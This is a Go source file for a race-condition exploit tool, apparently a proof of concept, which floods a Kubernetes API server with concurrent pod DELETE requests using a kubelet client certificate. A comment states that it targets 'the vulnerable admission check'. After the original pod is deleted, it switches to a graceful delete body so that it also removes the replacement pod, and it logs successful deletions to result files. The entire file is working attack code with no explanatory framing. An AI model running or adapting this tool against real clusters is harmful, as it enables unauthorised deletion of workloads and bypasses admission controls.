package main

import (
	"bytes"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"strconv"
	"sync"
	"sync/atomic"
	"time"
)

type statusResponse struct {
	Status  string `json:"status"`
	Reason  string `json:"reason"`
	Message string `json:"message"`
	Details struct {
		UID string `json:"uid"`
	} `json:"details"`
	Metadata struct {
		UID               string `json:"uid"`
		DeletionTimestamp string `json:"deletionTimestamp"`
	} `json:"metadata"`
}

type deleteOptions struct {
	APIVersion         string `json:"apiVersion"`
	Kind               string `json:"kind"`
	GracePeriodSeconds int64  `json:"gracePeriodSeconds"`
}

func mustRead(path string) []byte {
	b, err := os.ReadFile(path)
	if err != nil {
		panic(err)
	}
	return b
}

func main() {
	if len(os.Args) != 10 {
		fmt.Fprintln(os.Stderr, "usage: race-delete <server> <ca.pem> <client-cert.pem> <client-key.pem> <namespace> <pod> <old-uid> <duration-seconds> <workers>")
		os.Exit(2)
	}
	server, caPath, certPath, keyPath := os.Args[1], os.Args[2], os.Args[3], os.Args[4]
	namespace, podName, oldUID := os.Args[5], os.Args[6], os.Args[7]
	durationSeconds, _ := strconv.Atoi(os.Args[8])
	workers, _ := strconv.Atoi(os.Args[9])

	pair, err := tls.X509KeyPair(mustRead(certPath), mustRead(keyPath))
	if err != nil {
		fmt.Fprintf(os.Stderr, "load kubelet client certificate/key: %v\n", err)
		os.Exit(2)
	}
	caPool := x509.NewCertPool()
	if !caPool.AppendCertsFromPEM(mustRead(caPath)) {
		fmt.Fprintln(os.Stderr, "failed to load cluster CA")
		os.Exit(2)
	}
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{
			RootCAs:      caPool,
			Certificates: []tls.Certificate{pair},
			MinVersion:   tls.VersionTLS12,
		},
		MaxIdleConns:        workers * 2,
		MaxIdleConnsPerHost: workers * 2,
		IdleConnTimeout:     10 * time.Second,
	}
	client := &http.Client{Transport: transport, Timeout: 3 * time.Second}
	bodyImmediate, _ := json.Marshal(deleteOptions{APIVersion: "v1", Kind: "DeleteOptions", GracePeriodSeconds: 0})
	bodyGraceful, _ := json.Marshal(deleteOptions{APIVersion: "v1", Kind: "DeleteOptions", GracePeriodSeconds: 30})
	var useGraceful atomic.Bool
	url := fmt.Sprintf("%s/api/v1/namespaces/%s/pods/%s", server, namespace, podName)
	deadline := time.Now().Add(time.Duration(durationSeconds) * time.Second)

	var count200, count403, count404, count429, countOther, countErrors atomic.Int64
	var outputMu sync.Mutex
	var wg sync.WaitGroup

	for w := 0; w < workers; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for time.Now().Before(deadline) {
				body := bodyImmediate
				if useGraceful.Load() {
					body = bodyGraceful
				}
				req, err := http.NewRequest(http.MethodDelete, url, bytes.NewReader(body))
				if err != nil {
					countErrors.Add(1)
					continue
				}
				req.Header.Set("Content-Type", "application/json")
				resp, err := client.Do(req)
				if err != nil {
					countErrors.Add(1)
					continue
				}
				raw, _ := io.ReadAll(resp.Body)
				resp.Body.Close()

				switch resp.StatusCode {
				case http.StatusOK, http.StatusAccepted:
					count200.Add(1)
					var result statusResponse
					_ = json.Unmarshal(raw, &result)
					uid := result.Details.UID
					if uid == "" {
						uid = result.Metadata.UID
					}
					if uid == oldUID {
						// Delete the original Pod immediately, then use a non-zero
						// grace period for the replacement. This makes the vulnerable
						// admission check a single storage update rather than the
						// two-stage zero-grace delete path.
						useGraceful.Store(true)
					}
					outputMu.Lock()
					f, openErr := os.OpenFile(os.Getenv("RESULTS_FILE"), os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0600)
					if openErr == nil {
						_, _ = fmt.Fprintf(f, "%s,%d,%s,%s\n", time.Now().Format(time.RFC3339Nano), resp.StatusCode, uid, result.Metadata.DeletionTimestamp)
						_ = f.Close()
					}
					if uid == oldUID {
						_ = os.WriteFile(os.Getenv("OLD_DELETED_MARKER"), []byte("old Pod deletion observed\n"), 0600)
					}
					outputMu.Unlock()
				case http.StatusForbidden:
					count403.Add(1)
				case http.StatusNotFound:
					count404.Add(1)
				case http.StatusTooManyRequests:
					count429.Add(1)
				default:
					countOther.Add(1)
				}
			}
		}()
	}
	wg.Wait()
	transport.CloseIdleConnections()
	fmt.Printf("[RACE] HTTP 200/202=%d 403=%d 404=%d 429=%d other=%d errors=%d\n",
		count200.Load(), count403.Load(), count404.Load(), count429.Load(), countOther.Load(), countErrors.Load())
}
